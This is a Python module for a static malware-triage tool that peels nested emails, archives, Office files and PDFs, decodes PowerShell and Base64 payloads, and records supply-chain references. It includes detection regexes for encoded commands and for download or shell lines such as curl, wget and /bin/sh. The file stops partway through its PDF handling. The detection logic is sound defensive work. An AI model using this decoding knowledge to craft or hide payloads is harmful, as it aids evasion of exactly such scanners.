"""fixpoint_decomposer.py -- Universal Bounded Fixpoint Decomposer & Provenance-DAG Engine.

Pure-stdlib multi-format artifact peeler ("tu tach") and bounded BFS fixpoint
worklist runner ("tu noi") with SHA-256 / live-ref cycle deduplication, fail-closed
opaque boundary detection (encrypted ZIP / encrypted PDF), and zero-PII provenance
tagging (`SCHEMA_VERSION = "rewb.fixpoint_decomposer.v1"`).

Standalone CLI:
    python fixpoint_decomposer.py [<target>] [--max-depth 4] [--max-items 48] [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import base64
import binascii
import email
import email.policy
import gzip
import hashlib
import io
import json
import re
import struct
import sys
import tarfile
import tempfile
import time
import zipfile
import zlib
from collections import deque
from collections.abc import Callable
from pathlib import Path
from typing import Annotated, Any

import models
import tools_re
from models import Finding, FindingsDoc
from typed_graph import REG, Domain

__all__ = [
    "MAX_ARCHIVE_MEMBERS",
    "MAX_LIVE_REFS_PER_FILE",
    "MAX_MEMBER_BYTES",
    "MAX_TEXT_DEOBF_BYTES",
    "SCHEMA_VERSION",
    "TOOL_NAME",
    "decompose_artifact_bytes",
    "decompose_fixpoint_provenance",
    "main",
    "run_fixpoint_worklist",
]

SCHEMA_VERSION = "rewb.fixpoint_decomposer.v1"
TOOL_NAME = "fixpoint_decomposer"

MAX_MEMBER_BYTES = 8 * 1024 * 1024
MAX_ARCHIVE_MEMBERS = 24
MAX_TEXT_DEOBF_BYTES = 1 * 1024 * 1024
MAX_LIVE_REFS_PER_FILE = 16
_MAX_TOOL_PROBE_BYTES = 16 * 1024 * 1024

_BINARY_MAGICS: tuple[bytes, ...] = (
    b"PK\x03\x04",
    b"MZ",
    b"\x7fELF",
    b"%PDF-",
    b"{\\rtf",
    b"\x1f\x8b",
    b"BZh",
    b"\xfd7zXZ\x00",
    b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1",
)

_SCRIPT_OR_TEXT_EXTS: frozenset[str] = frozenset({
    ".ps1",
    ".psm1",
    ".py",
    ".js",
    ".mjs",
    ".cjs",
    ".ts",
    ".sh",
    ".bash",
    ".zsh",
    ".bat",
    ".cmd",
    ".yml",
    ".yaml",
    ".toml",
    ".json",
    ".md",
    ".txt",
    ".cfg",
    ".ini",
    ".dockerfile",
})

_SCRIPT_OR_TEXT_NAMES: frozenset[str] = frozenset({
    "dockerfile",
    "containerfile",
    "requirements.txt",
    "pyproject.toml",
    "package.json",
})

_HF_NON_MODEL_NAMESPACES: frozenset[str] = frozenset({
    "datasets",
    "spaces",
    "docs",
    "blog",
    "api",
    "models",
    "settings",
    "login",
    "organizations",
    "pricing",
    "enterprise",
    "join",
    "posts",
    "papers",
    "collections",
    "chat",
    "tasks",
    "inference-endpoints",
})

_TRUSTED_OCI_REGISTRIES: frozenset[str] = frozenset({
    "docker.io",
    "index.docker.io",
    "registry-1.docker.io",
    "ghcr.io",
    "gcr.io",
    "quay.io",
    "mcr.microsoft.com",
    "public.ecr.aws",
    "registry.k8s.io",
})

_EMAIL_FROM_RE = re.compile(rb"(?im)^from:\s*\S+")
_EMAIL_HDR2_RE = re.compile(rb"(?im)^(?:subject|mime-version|content-type):\s*\S+")
_PDF_ENCRYPT_RE = re.compile(rb"/Encrypt\b")
_PDF_EMBEDDED_RE = re.compile(rb"/EmbeddedFile\b")
_PDF_FLATE_RE = re.compile(rb"/(?:FlateDecode|Fl)\b")
_PDF_FILENAME_RE = re.compile(rb"/(?:UF|F)\s*\(([^()]{1,128})\)")
_RTF_OBJDATA_RE = re.compile(rb"\\objdata\b[\s\r\n]*([0-9A-Fa-f\s\r\n]{64,})")

_PS1_ENC_RE = re.compile(
    r"(?i)-(?:enc|encodedcommand)\b\s+['\"]?([A-Za-z0-9+/=]{20,})['\"]?"
)
_B64_CALL_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(r"b64decode\(\s*[bBrRuU]?['\"]([A-Za-z0-9+/=\s]{40,})['\"]\s*\)"),
    re.compile(r"atob\(\s*['\"]([A-Za-z0-9+/=\s]{40,})['\"]\s*\)"),
    re.compile(r"FromBase64String\(\s*['\"]([A-Za-z0-9+/=\s]{40,})['\"]\s*\)"),
    re.compile(r"['\"]?([A-Za-z0-9+/]{48,}={0,2})['\"]?\s*\|\s*base64\s+(?:-d|--decode|-D)\b"),
)

_HF_URI_RE = re.compile(r"\bhf://([A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+(?:@[A-Za-z0-9_.-]+)?)")
_HF_HTTPS_RE = re.compile(
    r"https?://(?:www\.)?huggingface\.co/([A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+)"
)
_FROM_PRETRAINED_RE = re.compile(
    r"from_pretrained\(\s*['\"]([A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+)['\"]"
)
_PURL_RE = re.compile(r"\bpkg:(?:pypi|npm|cargo|maven|golang)/[^\s'\"<>)]+")
_OCI_URI_RE = re.compile(r"\b(?:oci|docker)://[^\s'\"<>)]+")
_GIT_URI_RE = re.compile(r"\bgit\+https?://[^\s'\"<>)]+")

_DOCKER_FROM_HEADER_RE = re.compile(r"(?im)^\s*FROM\s+(?:--\S+\s+)*\S+")
_DOCKER_BODY_INSTR_RE = re.compile(r"(?im)^\s*(?:RUN|COPY|ADD|CMD|ENTRYPOINT)\s+")
_DOCKER_FROM_PARSE_RE = re.compile(
    r"(?i)^\s*FROM\s+(?:--\S+\s+)*([^\s#]+)(?:\s+AS\s+([A-Za-z0-9_.-]+))?"
)
_SHA256_DIGEST_RE = re.compile(r"@sha256:[0-9a-fA-F]{64}$")
_WIN_ILLEGAL_FS_RE = re.compile(r'[<>:"/\\|?*\x00-\x1f]+')


def _safe_artifact_name(value: str, fallback: str = "artifact.bin") -> str:
    """Return a clean basename with zero host-path PII."""
    raw = str(value or "").strip()
    if not raw:
        return fallback
    stripped = models.strip_host_path(raw)
    if not stripped:
        return fallback
    if "://" in stripped:
        tail = stripped.split("://", 1)[1].rstrip("/").rsplit("/", 1)[-1]
        stripped = models.strip_host_path(tail) or fallback
    return stripped or fallback


def _safe_live_ref(uri: str) -> str:
    """Sanitize a live supply-chain reference URI while preserving `pkg:` and `scheme://`."""
    s = str(uri or "").strip().rstrip(".,;:'\")]}>")
    if not s or any(ch.isspace() for ch in s) or "\\" in s:
        return ""
    low = s.lower()
    cleaned = s if low.startswith("pkg:") else models.strip_host_path(s)
    if not cleaned:
        return ""
    if models._find_host_path_leak(cleaned) is not None:
        return ""
    return cleaned


def _safe_fs_filename(name: str, fallback: str = "child.bin") -> str:
    """Convert a sanitized child basename into a Windows/POSIX-safe single filename."""
    base = _safe_artifact_name(name, fallback)
    cleaned = _WIN_ILLEGAL_FS_RE.sub("_", base).strip(" .")
    if not cleaned or cleaned in {".", ".."}:
        return fallback
    return cleaned[:120]


def _sanitize_no_pii(obj: Any, extra_prefixes: tuple[str, ...] = ()) -> Any:
    """Recursively strip temporary workspace paths and host-path PII without mangling URIs."""
    if isinstance(obj, str):
        s = obj
        for pref in extra_prefixes:
            if pref and pref in s:
                s = s.replace(pref, "")
        low = s.lower()
        if low.startswith("pkg:") and "\\" not in s and models._find_host_path_leak(s) is None:
            return s
        if models._ABS_HOST_PATH_RE.match(s):
            return models.strip_host_path(s)
        if models._HOST_PATH_LEAK_RE.search(s):
            return models._HOST_PATH_LEAK_RE.sub(lambda m: models.strip_host_path(m.group(0)), s)
        return s
    if isinstance(obj, dict):
        return {str(k): _sanitize_no_pii(v, extra_prefixes) for k, v in obj.items()}
    if isinstance(obj, (list, tuple)):
        return [_sanitize_no_pii(v, extra_prefixes) for v in obj]
    return obj


_PRIORITY0_EXTS: frozenset[str] = frozenset({
    ".exe", ".dll", ".so", ".dylib", ".elf", ".bin", ".com", ".scr", ".sys", ".msi",
    ".ps1", ".psm1", ".py", ".js", ".mjs", ".cjs", ".vbs", ".vbe", ".hta", ".sh", ".bash", ".bat", ".cmd",
    ".zip", ".tar", ".tgz", ".gz", ".xz", ".bz2", ".7z", ".rar", ".apk", ".jar", ".whl", ".ipa", ".deb", ".iso",
    ".pdf", ".docx", ".xlsx", ".pptx", ".docm", ".xlsm", ".pptm", ".rtf", ".eml", ".mht", ".mhtml",
    ".pkl", ".pickle", ".pt", ".pth", ".gguf", ".onnx", ".safetensors", ".wasm", ".sol",
})
_PRIORITY1_EXTS: frozenset[str] = frozenset({
    ".yml", ".yaml", ".json", ".toml", ".tf", ".hcl", ".env", ".ini", ".cfg", ".xml", ".html", ".htm", ".svg",
})


def _archive_member_priority(name: str) -> int:
    """Rank archive members so executables/scripts/archives are never evicted by benign padding files."""
    low = name.replace("\\", "/").strip("/").lower()
    base = low.rsplit("/", 1)[-1]
    ext = Path(base).suffix
    if ext in _PRIORITY0_EXTS:
        return 0
    if ext in _PRIORITY1_EXTS or "dockerfile" in base or base in _SCRIPT_OR_TEXT_NAMES:
        return 1
    return 2


def _mime_fallback_name(ctype: str, index: int) -> str:
    ext_map = {
        "application/zip": ".zip",
        "application/x-zip-compressed": ".zip",
        "application/gzip": ".gz",
        "application/x-gzip": ".gz",
        "application/x-tar": ".tar",
        "application/pdf": ".pdf",
        "application/rtf": ".rtf",
        "application/json": ".json",
        "application/javascript": ".js",
        "text/javascript": ".js",
        "text/x-python": ".py",
        "text/x-script.python": ".py",
        "text/x-shellscript": ".sh",
        "text/x-powershell": ".ps1",
    }
    ext = ext_map.get(ctype, ".bin")
    return f"attachment_{index}{ext}"


def _printable_ratio(text: str) -> float:
    if not text:
        return 0.0
    good = sum(
        1
        for ch in text
        if ch in "\t\r\n" or (32 <= ord(ch) < 127) or (ord(ch) >= 160 and ch.isprintable())
    )
    return good / len(text)


def _is_printable_utf8_bytes(raw: bytes, *, threshold: float = 0.85) -> bool:
    if not raw or b"\x00" in raw:
        return False
    try:
        decoded = raw.decode("utf-8")
    except UnicodeDecodeError:
        return False
    return _printable_ratio(decoded) >= threshold


def _decode_script_or_text(buf: bytes, low_name: str) -> str | None:
    """Decode `buf` as UTF-8 (or UTF-16LE BOM for `.ps1`/`.bat`/`.cmd`) if printable text/script."""
    if not buf or len(buf) > MAX_TEXT_DEOBF_BYTES:
        return None
    if buf.startswith(_BINARY_MAGICS):
        return None
    if buf.startswith(b"\xff\xfe") and low_name.endswith((".ps1", ".psm1", ".bat", ".cmd")):
        try:
            s16 = buf[2:].decode("utf-16le")
        except UnicodeDecodeError:
            return None
        if "\x00" not in s16 and _printable_ratio(s16) >= 0.80:
            return s16
        return None
    if b"\x00" in buf:
        return None
    ext = Path(low_name).suffix
    known_text = (
        ext in _SCRIPT_OR_TEXT_EXTS
        or low_name in _SCRIPT_OR_TEXT_NAMES
        or "dockerfile" in low_name
    )
    try:
        decoded = buf.decode("utf-8-sig")
    except UnicodeDecodeError:
        if known_text:
            decoded = buf.decode("utf-8", errors="replace")
            return decoded if _printable_ratio(decoded) >= 0.85 else None
        return None
    if known_text or _printable_ratio(decoded) >= 0.85:
        return decoded
    return None


def _decode_b64_relaxed(token: str) -> bytes | None:
    cleaned = re.sub(r"\s+", "", token)
    if len(cleaned) < 16:
        return None
    rem = len(cleaned) % 4
    if rem == 1:
        return None
    if rem:
        cleaned += "=" * (4 - rem)
    try:
        return base64.b64decode(cleaned, validate=False)
    except (binascii.Error, ValueError):
        return None


def _decode_ps1_encoded_command(token: str) -> bytes | None:
    raw = _decode_b64_relaxed(token)
    if not raw or len(raw) > MAX_MEMBER_BYTES:
        return None
    if len(raw) >= 4 and len(raw) % 2 == 0:
        try:
            s16 = raw.decode("utf-16le")
        except UnicodeDecodeError:
            s16 = ""
        if s16 and "\x00" not in s16:
            ascii_good = sum(1 for ch in s16 if ch in "\t\r\n" or 32 <= ord(ch) < 127)
            if (ascii_good / len(s16)) >= 0.75:
                return s16.encode("utf-8")
    if _is_printable_utf8_bytes(raw, threshold=0.85):
        return raw
    return None


def _maybe_inflate_b64_payload(raw: bytes) -> bytes:
    if raw.startswith(b"\x1f\x8b"):
        try:
            d_obj = zlib.decompressobj(16 + zlib.MAX_WBITS)
            out = d_obj.decompress(raw, MAX_MEMBER_BYTES + 1)
            if 0 < len(out) <= MAX_MEMBER_BYTES and not d_obj.unconsumed_tail:
                return out
        except (zlib.error, EOFError, OSError):
            try:
                out = gzip.decompress(raw)
                if 0 < len(out) <= MAX_MEMBER_BYTES:
                    return out
            except (OSError, EOFError, zlib.error):
                pass
    elif len(raw) >= 2 and raw[0] == 0x78 and raw[1] in (0x01, 0x5E, 0x9C, 0xDA):
        try:
            d_obj = zlib.decompressobj()
            out = d_obj.decompress(raw, MAX_MEMBER_BYTES + 1)
            if 0 < len(out) <= MAX_MEMBER_BYTES and not d_obj.unconsumed_tail:
                return out
        except zlib.error:
            pass
    return raw


def _infer_decoded_text_filename(decoded: bytes, index: int) -> str:
    suffix = "" if index == 0 else f"_{index}"
    text = decoded.decode("utf-8", errors="replace")
    head = text.lstrip()[:256]
    if head.startswith("#!") and ("sh" in head.splitlines()[0] or "bash" in head.splitlines()[0]):
        return f"decoded_payload{suffix}.sh"
    if head.startswith("#!") and "python" in head.splitlines()[0]:
        return f"decoded_payload{suffix}.py"
    if re.search(r"\b(?:import\s+\w+|from\s+\w+\s+import|def\s+\w+\s*\(|from_pretrained\s*\()", text):
        return f"decoded_payload{suffix}.py"
    if re.search(r"(?:^|\n)\s*(?:curl|wget|chmod\s+\+x|export\s+\w+=|/bin/(?:ba)?sh)\b", text):
        return f"decoded_payload{suffix}.sh"
    return f"decoded_payload{suffix}.py"


def _extract_deobfuscated_payloads(text: str) -> list[tuple[str, str, bytes]]:
    """Extract `(name, relation, payload_bytes)` from PowerShell `-enc` and standalone Base64 calls."""
    results: list[tuple[str, str, bytes]] = []

    for idx, match in enumerate(_PS1_ENC_RE.finditer(text)):
        if idx >= 8:
            break
        decoded_ps1 = _decode_ps1_encoded_command(match.group(1))
        if decoded_ps1:
            stage_name = "decoded_ps1_stage.ps1" if idx == 0 else f"decoded_ps1_stage_{idx}.ps1"
            results.append((stage_name, "deobf_ps1_enc", decoded_ps1))

    b64_idx = 0
    for pat in _B64_CALL_PATTERNS:
        for match in pat.finditer(text):
            if b64_idx >= 8:
                break
            raw = _decode_b64_relaxed(match.group(1))
            if not raw or len(raw) > MAX_MEMBER_BYTES:
                continue
            inflated = _maybe_inflate_b64_payload(raw)
            if not (0 < len(inflated) <= MAX_MEMBER_BYTES):
                continue
            if inflated.startswith((b"MZ", b"\x7fELF", b"PK\x03\x04", b"%PDF-")):
                suffix = "" if b64_idx == 0 else f"_{b64_idx}"
                results.append((f"decoded_payload{suffix}.bin", "deobf_base64_payload", inflated))
                b64_idx += 1
            elif _is_printable_utf8_bytes(inflated, threshold=0.85):
                fname = _infer_decoded_text_filename(inflated, b64_idx)
                results.append((fname, "deobf_base64_payload", inflated))
                b64_idx += 1

    return results


def _should_emit_dockerfile_image(image: str) -> bool:
    """Return True when an embedded OCI/Docker image points to an external/untrusted registry or raw IP.

    Trusted-registry `:latest`/tag hygiene is already covered by `iac.container.root_user_or_latest_tag`
    (`hardening_advisory`), so fixpoint live-ref bridging only pivots on untrusted/raw-IP registries.
    """
    without_digest = image.split("@", 1)[0].strip().lstrip("/")
    parts = without_digest.split("/")
    has_explicit_host = len(parts) >= 2 and (
        "." in parts[0] or ":" in parts[0] or parts[0].lower() == "localhost"
    )
    if not has_explicit_host:
        return False
    reg_host = parts[0].split(":", 1)[0].lower()
    return bool(reg_host not in _TRUSTED_OCI_REGISTRIES and not reg_host.endswith(".pkg.dev"))


def _extract_supply_chain_refs(
    text: str,
    *,
    artifact_name: str,
    allow_from_pretrained: bool = True,
    is_dockerfile: bool | None = None,
) -> list[str]:
    """Extract up to `MAX_LIVE_REFS_PER_FILE` unique supply-chain references from text."""
    refs: list[str] = []
    seen: set[str] = set()

    def _add(candidate: str) -> None:
        if len(refs) >= MAX_LIVE_REFS_PER_FILE:
            return
        clean = _safe_live_ref(candidate)
        if clean and clean not in seen:
            seen.add(clean)
            refs.append(clean)

    for m in _HF_URI_RE.finditer(text):
        body = m.group(1).rstrip(".,;:'\")]}>")
        org = body.split("/", 1)[0].lower()
        if org and org not in _HF_NON_MODEL_NAMESPACES:
            _add(f"hf://{body}")

    for m in _HF_HTTPS_RE.finditer(text):
        repo_pair = m.group(1).rstrip(".,;:'\")]}>")
        org, _, repo_name = repo_pair.partition("/")
        if not org or not repo_name or org.lower() in _HF_NON_MODEL_NAMESPACES:
            continue
        if repo_name.lower().endswith(".git"):
            _add(f"git+https://huggingface.co/{org}/{repo_name}")
        else:
            _add(f"hf://{org}/{repo_name}")

    if allow_from_pretrained:
        for m in _FROM_PRETRAINED_RE.finditer(text):
            repo_pair = m.group(1).strip().strip("/")
            org, _, repo_name = repo_pair.partition("/")
            if org and repo_name and org.lower() not in _HF_NON_MODEL_NAMESPACES:
                _add(f"hf://{org}/{repo_name}")

    for m in _PURL_RE.finditer(text):
        _add(m.group(0))

    for m in _OCI_URI_RE.finditer(text):
        oci_full = m.group(0).rstrip(".,;:'\")]}>")
        _, _, oci_img = oci_full.partition("://")
        if _should_emit_dockerfile_image(oci_img):
            _add(oci_full)

    for m in _GIT_URI_RE.finditer(text):
        _add(m.group(0))

    low_name = artifact_name.lower()
    check_docker = (
        is_dockerfile
        if is_dockerfile is not None
        else (
            "dockerfile" in low_name
            or low_name == "containerfile"
            or (bool(_DOCKER_FROM_HEADER_RE.search(text)) and bool(_DOCKER_BODY_INSTR_RE.search(text)))
        )
    )
    if check_docker:
        stage_aliases: set[str] = set()
        for raw_line in text.splitlines():
            m = _DOCKER_FROM_PARSE_RE.match(raw_line)
            if not m:
                continue
            image = m.group(1).strip().strip("'\"")
            alias = (m.group(2) or "").strip().lower()
            img_base = image.split(":", 1)[0].split("@", 1)[0].lower()
            if (
                image
                and img_base != "scratch"
                and not image.startswith("$")
                and img_base not in stage_aliases
                and _should_emit_dockerfile_image(image)
            ):
                _add(f"docker://{image}")
            if alias:
                stage_aliases.add(alias)

    return refs


def _extract_pdf_streams(buf: bytes) -> list[tuple[str, bytes]]:
    """Linearly scan PDF `stream ... endstream` blocks and inflate `/EmbeddedFile` or magic streams."""
    out: list[tuple[str, bytes]] = []
    pos = 0
    stream_idx = 0
    n = len(buf)
    while pos < n and len(out) < MAX_ARCHIVE_MEMBERS:
        s_pos = buf.find(b"stream", pos)
        if s_pos < 0:
            break
        if s_pos > 0 and buf[s_pos - 1 : s_pos] not in (b">", b" ", b"\t", b"\r", b"\n"):
            pos = s_pos + 6
            continue
        after = s_pos + 6
        if buf[after : after + 2] == b"\r\n":
            data_start = after + 2
        elif buf[after : after + 1] == b"\n":
            data_start = after + 1
        else:
            pos = after
            continue

        e_pos = buf.find(b"endstream", data_start)
        if e_pos < 0:
            break
        pos = e_pos + 9

        raw_stream = buf[data_start:e_pos]
        if raw_stream.endswith(b"\r\n"):
            raw_trimmed = raw_stream[:-2]
        elif raw_stream.endswith((b"\n", b"\r")):
            raw_trimmed = raw_stream[:-1]
        else:
            raw_trimmed = raw_stream

        win_start = max(0, s_pos - 1024)
        dict_window = buf[win_start:s_pos]
        obj_pos = dict_window.rfind(b"obj")
        if obj_pos >= 0:
            dict_window = dict_window[obj_pos:]

        is_emb = bool(_PDF_EMBEDDED_RE.search(dict_window))
        is_flate = bool(_PDF_FLATE_RE.search(dict_window))

        decoded: bytes | None = None
        if is_flate or raw_trimmed[:1] == b"\x78":
            for candidate in (raw_trimmed, raw_stream):
                if not candidate:
                    continue
                try:
                    d_obj = zlib.decompressobj()
                    inflated = d_obj.decompress(candidate, MAX_MEMBER_BYTES + 1)
                    if 0 < len(inflated) <= MAX_MEMBER_BYTES and not d_obj.unconsumed_tail:
                        decoded = inflated
                        break
                except zlib.error:
                    continue
        if (
            decoded is None
            and not is_flate
            and 0 < len(raw_trimmed) <= MAX_MEMBER_BYTES
            and (is_emb or raw_trimmed.startswith((b"MZ", b"\x7fELF", b"PK\x03\x04")))
        ):
            decoded = raw_trimmed

        if decoded is not None and (
            is_emb or decoded.startswith((b"MZ", b"\x7fELF", b"PK\x03\x04"))
        ):
            fn_match = _PDF_FILENAME_RE.search(dict_window)
            if fn_match:
                raw_fn = fn_match.group(1).decode("latin-1", errors="replace")
                sname = _safe_artifact_name(raw_fn, f"pdf_stream_{stream_idx}.bin")
            elif decoded.startswith(b"MZ"):
                sname = f"pdf_stream_{stream_idx}.exe"
            elif decoded.startswith(b"\x7fELF"):
                sname = f"pdf_stream_{stream_idx}.elf"
            elif decoded.startswith(b"PK\x03\x04"):
                sname = f"pdf_stream_{stream_idx}.zip"
            else:
                sname = f"pdf_stream_{stream_idx}.bin"
            out.append((sname, decoded))
            stream_idx += 1

    return out


def decompose_artifact_bytes(
    data: bytes,
    artifact_name: str,
    *,
    depth: int = 0,
) -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    """Peel one layer of nested containers, documents, keyless obfuscation, or supply-chain refs.

    Returns `(child_yields, boundary_findings)`.
    """
    _ = depth  # Interface depth hook for caller telemetry / depth-aware diagnostics.
    if not isinstance(data, (bytes, bytearray)) or len(data) == 0:
        return [], []

    buf = bytes(data)
    safe_name = _safe_artifact_name(artifact_name)
    low_name = safe_name.lower()
    self_sha = hashlib.sha256(buf).hexdigest()

    child_yields: list[dict[str, Any]] = []
    boundary_findings: list[dict[str, Any]] = []
    local_seen: set[str] = {f"sha256:{self_sha}"}

    def _emit_bytes(name: str, relation: str, payload: bytes) -> None:
        if not payload or len(payload) > MAX_MEMBER_BYTES:
            return
        key = "sha256:" + hashlib.sha256(payload).hexdigest()
        if key in local_seen:
            return
        local_seen.add(key)
        child_yields.append({
            "name": _safe_artifact_name(name, "payload.bin"),
            "relation": relation,
            "kind": "bytes",
            "payload": payload,
            "ref_uri": None,
        })

    def _emit_ref(ref_uri: str, relation: str) -> None:
        clean = _safe_live_ref(ref_uri)
        if not clean:
            return
        key = f"ref:{clean}"
        if key in local_seen:
            return
        local_seen.add(key)
        child_yields.append({
            "name": clean,
            "relation": relation,
            "kind": "live_ref",
            "payload": None,
            "ref_uri": clean,
        })

    # A. RFC 5322 Email / MHTML
    head_2k = buf[:2048]
    is_email = (not buf.startswith(_BINARY_MAGICS)) and (
        low_name.endswith((".eml", ".mht", ".mhtml"))
        or (bool(_EMAIL_FROM_RE.search(head_2k)) and bool(_EMAIL_HDR2_RE.search(head_2k)))
    )
    if is_email:
        try:
            msg = email.message_from_bytes(buf, policy=email.policy.default)
        except Exception:
            msg = None
        if msg is not None:
            for idx, part in enumerate(msg.walk()):
                if part.is_multipart():
                    continue
                ctype = (part.get_content_type() or "application/octet-stream").lower()
                cdisp = (part.get_content_disposition() or "").lower()
                fname = part.get_filename()
                try:
                    raw_part = part.get_payload(decode=True)
                except Exception:
                    raw_part = None
                if not isinstance(raw_part, bytes) or len(raw_part) == 0:
                    continue

                is_attachment = (
                    bool(fname)
                    or cdisp == "attachment"
                    or ctype.startswith(("application/", "model/"))
                    or ctype in {
                        "text/x-python",
                        "text/x-script.python",
                        "text/x-shellscript",
                        "text/javascript",
                        "text/x-powershell",
                    }
                )
                if is_attachment and len(raw_part) <= MAX_MEMBER_BYTES:
                    att_name = (
                        _safe_artifact_name(fname, _mime_fallback_name(ctype, idx))
                        if fname
                        else _mime_fallback_name(ctype, idx)
                    )
                    _emit_bytes(att_name, "mime_attachment", raw_part)

                if ctype.startswith("text/") and len(raw_part) <= MAX_TEXT_DEOBF_BYTES:
                    body_text = raw_part.decode("utf-8", errors="replace")
                    for ref in _extract_supply_chain_refs(
                        body_text,
                        artifact_name="email_body.txt",
                        allow_from_pretrained=True,
                        is_dockerfile=False,
                    ):
                        _emit_ref(ref, "email_url_ref")
                    if not is_attachment:
                        for d_name, d_rel, d_bytes in _extract_deobfuscated_payloads(body_text):
                            _emit_bytes(d_name, d_rel, d_bytes)
            return child_yields, boundary_findings

    # B1 & C1. ZIP Archives + Fail-Closed Encrypted ZIP + OOXML Embedded Payloads
    if buf[:4] == b"PK\x03\x04":
        try:
            with zipfile.ZipFile(io.BytesIO(buf), "r") as zf:
                infos = zf.infolist()
                norm_names = {zi.filename.replace("\\", "/").lstrip("/") for zi in infos}
                is_ooxml = low_name.endswith(
                    (".docx", ".xlsx", ".pptx", ".docm", ".xlsm", ".pptm")
                ) or ("[Content_Types].xml" in norm_names)
                is_apk = low_name.endswith(".apk")

                if is_ooxml:
                    extracted = 0
                    for idx, zi in enumerate(infos):
                        if zi.is_dir() or zi.filename.endswith(("/", "\\")):
                            continue
                        norm_m = zi.filename.replace("\\", "/").lstrip("/")
                        low_m = norm_m.lower()
                        is_emb_target = low_m.startswith(
                            ("word/embeddings/", "xl/embeddings/", "ppt/embeddings/")
                        ) or (low_m.rsplit("/", 1)[-1] == "vbaproject.bin")
                        if not is_emb_target:
                            continue
                        safe_member = _safe_artifact_name(norm_m, f"ooxml_embed_{idx}.bin")
                        if (zi.flag_bits & 0x1) != 0 or zi.compress_type == 99:
                            boundary_findings.append({
                                "rule": "container.archive.encrypted_opaque_payload",
                                "severity": "medium",
                                "tool": TOOL_NAME,
                                "message": (
                                    f"Archive `{safe_name}` contains password-encrypted member "
                                    f"`{safe_member}` that cannot be statically decomposed."
                                ),
                                "evidence": {"member": safe_member, "encrypted": True},
                            })
                            continue
                        if extracted >= MAX_ARCHIVE_MEMBERS or not (0 < zi.file_size <= MAX_MEMBER_BYTES):
                            continue
                        try:
                            with zf.open(zi, "r") as fp:
                                mbytes = fp.read(MAX_MEMBER_BYTES + 1)
                        except (OSError, RuntimeError, zipfile.BadZipFile, zlib.error, EOFError):
                            continue
                        if 0 < len(mbytes) <= MAX_MEMBER_BYTES:
                            _emit_bytes(safe_member, "ooxml_embedded", mbytes)
                            extracted += 1
                    return child_yields, boundary_findings

                if not is_apk:
                    extracted = 0
                    ranked_infos = sorted(
                        enumerate(infos),
                        key=lambda pair: (_archive_member_priority(pair[1].filename), pair[0]),
                    )
                    for idx, zi in ranked_infos:
                        if zi.is_dir() or zi.filename.endswith(("/", "\\")):
                            continue
                        safe_member = _safe_artifact_name(zi.filename, f"member_{idx}.bin")
                        if (zi.flag_bits & 0x1) != 0 or zi.compress_type == 99:
                            boundary_findings.append({
                                "rule": "container.archive.encrypted_opaque_payload",
                                "severity": "medium",
                                "tool": TOOL_NAME,
                                "message": (
                                    f"Archive `{safe_name}` contains password-encrypted member "
                                    f"`{safe_member}` that cannot be statically decomposed."
                                ),
                                "evidence": {"member": safe_member, "encrypted": True},
                            })
                            continue
                        unix_mode = (zi.external_attr >> 16) & 0xFFFF
                        if (unix_mode & 0xF000) == 0xA000:
                            continue
                        if ".." in zi.filename.replace("\\", "/").split("/"):
                            continue
                        if extracted >= MAX_ARCHIVE_MEMBERS or not (0 < zi.file_size <= MAX_MEMBER_BYTES):
                            continue
                        try:
                            with zf.open(zi, "r") as fp:
                                mbytes = fp.read(MAX_MEMBER_BYTES + 1)
                        except (OSError, RuntimeError, zipfile.BadZipFile, zlib.error, EOFError):
                            continue
                        if 0 < len(mbytes) <= MAX_MEMBER_BYTES:
                            _emit_bytes(safe_member, "archive_member", mbytes)
                            extracted += 1
                    return child_yields, boundary_findings
        except (zipfile.BadZipFile, OSError, ValueError, EOFError):
            pass

    # B2. TAR / TGZ / TAR.GZ / TAR.XZ / TAR.BZ2 (plus single-stream .gz fallback)
    is_tar_candidate = (
        low_name.endswith((".tar", ".tgz", ".tar.gz", ".txz", ".tar.xz", ".tbz", ".tbz2", ".tar.bz2"))
        or (len(buf) > 262 and buf[257:262] == b"ustar")
        or buf.startswith((b"\x1f\x8b", b"BZh", b"\xfd7zXZ\x00"))
    )
    if is_tar_candidate:
        handled_tar = False
        try:
            with tarfile.open(fileobj=io.BytesIO(buf), mode="r:*") as tf:
                handled_tar = True
                extracted = 0
                ranked_members = sorted(
                    enumerate(tf.getmembers()),
                    key=lambda pair: (_archive_member_priority(pair[1].name), pair[0]),
                )
                for idx, tm in ranked_members:
                    if extracted >= MAX_ARCHIVE_MEMBERS:
                        break
                    if not tm.isfile():
                        continue
                    if ".." in tm.name.replace("\\", "/").split("/"):
                        continue
                    if not (0 < tm.size <= MAX_MEMBER_BYTES):
                        continue
                    try:
                        fobj = tf.extractfile(tm)
                        if fobj is None:
                            continue
                        mbytes = fobj.read(MAX_MEMBER_BYTES + 1)
                    except (tarfile.TarError, OSError, EOFError):
                        continue
                    if 0 < len(mbytes) <= MAX_MEMBER_BYTES:
                        safe_member = _safe_artifact_name(tm.name, f"tar_member_{idx}.bin")
                        _emit_bytes(safe_member, "archive_member", mbytes)
                        extracted += 1
        except (tarfile.TarError, OSError, EOFError, zlib.error):
            handled_tar = False

        if handled_tar:
            return child_yields, boundary_findings

        if buf.startswith(b"\x1f\x8b"):
            try:
                d_obj = zlib.decompressobj(16 + zlib.MAX_WBITS)
                gunzipped = d_obj.decompress(buf, MAX_MEMBER_BYTES + 1)
                if 0 < len(gunzipped) <= MAX_MEMBER_BYTES and not d_obj.unconsumed_tail:
                    inner_name = (
                        safe_name[:-3]
                        if low_name.endswith(".gz") and len(safe_name) > 3
                        else f"{safe_name}.bin"
                    )
                    _emit_bytes(inner_name, "archive_member", gunzipped)
                    return child_yields, boundary_findings
            except zlib.error:
                pass

    # C2. PDF Fail-Closed `/Encrypt` + `/EmbeddedFile` & Compressed Binary Streams
    if b"%PDF-" in buf[:1024]:
        if _PDF_ENCRYPT_RE.search(buf) is not None:
            boundary_findings.append({
                "rule": "doc.pdf.encrypted_opaque_payload",
                "severity": "medium",
                "tool": TOOL_NAME,
                "message": (
                    f"PDF `{safe_name}` uses `/Encrypt` dictionary; encrypted streams "
                    "are opaque to static decomposition."
                ),
                "evidence": {"encrypted": True},
            })
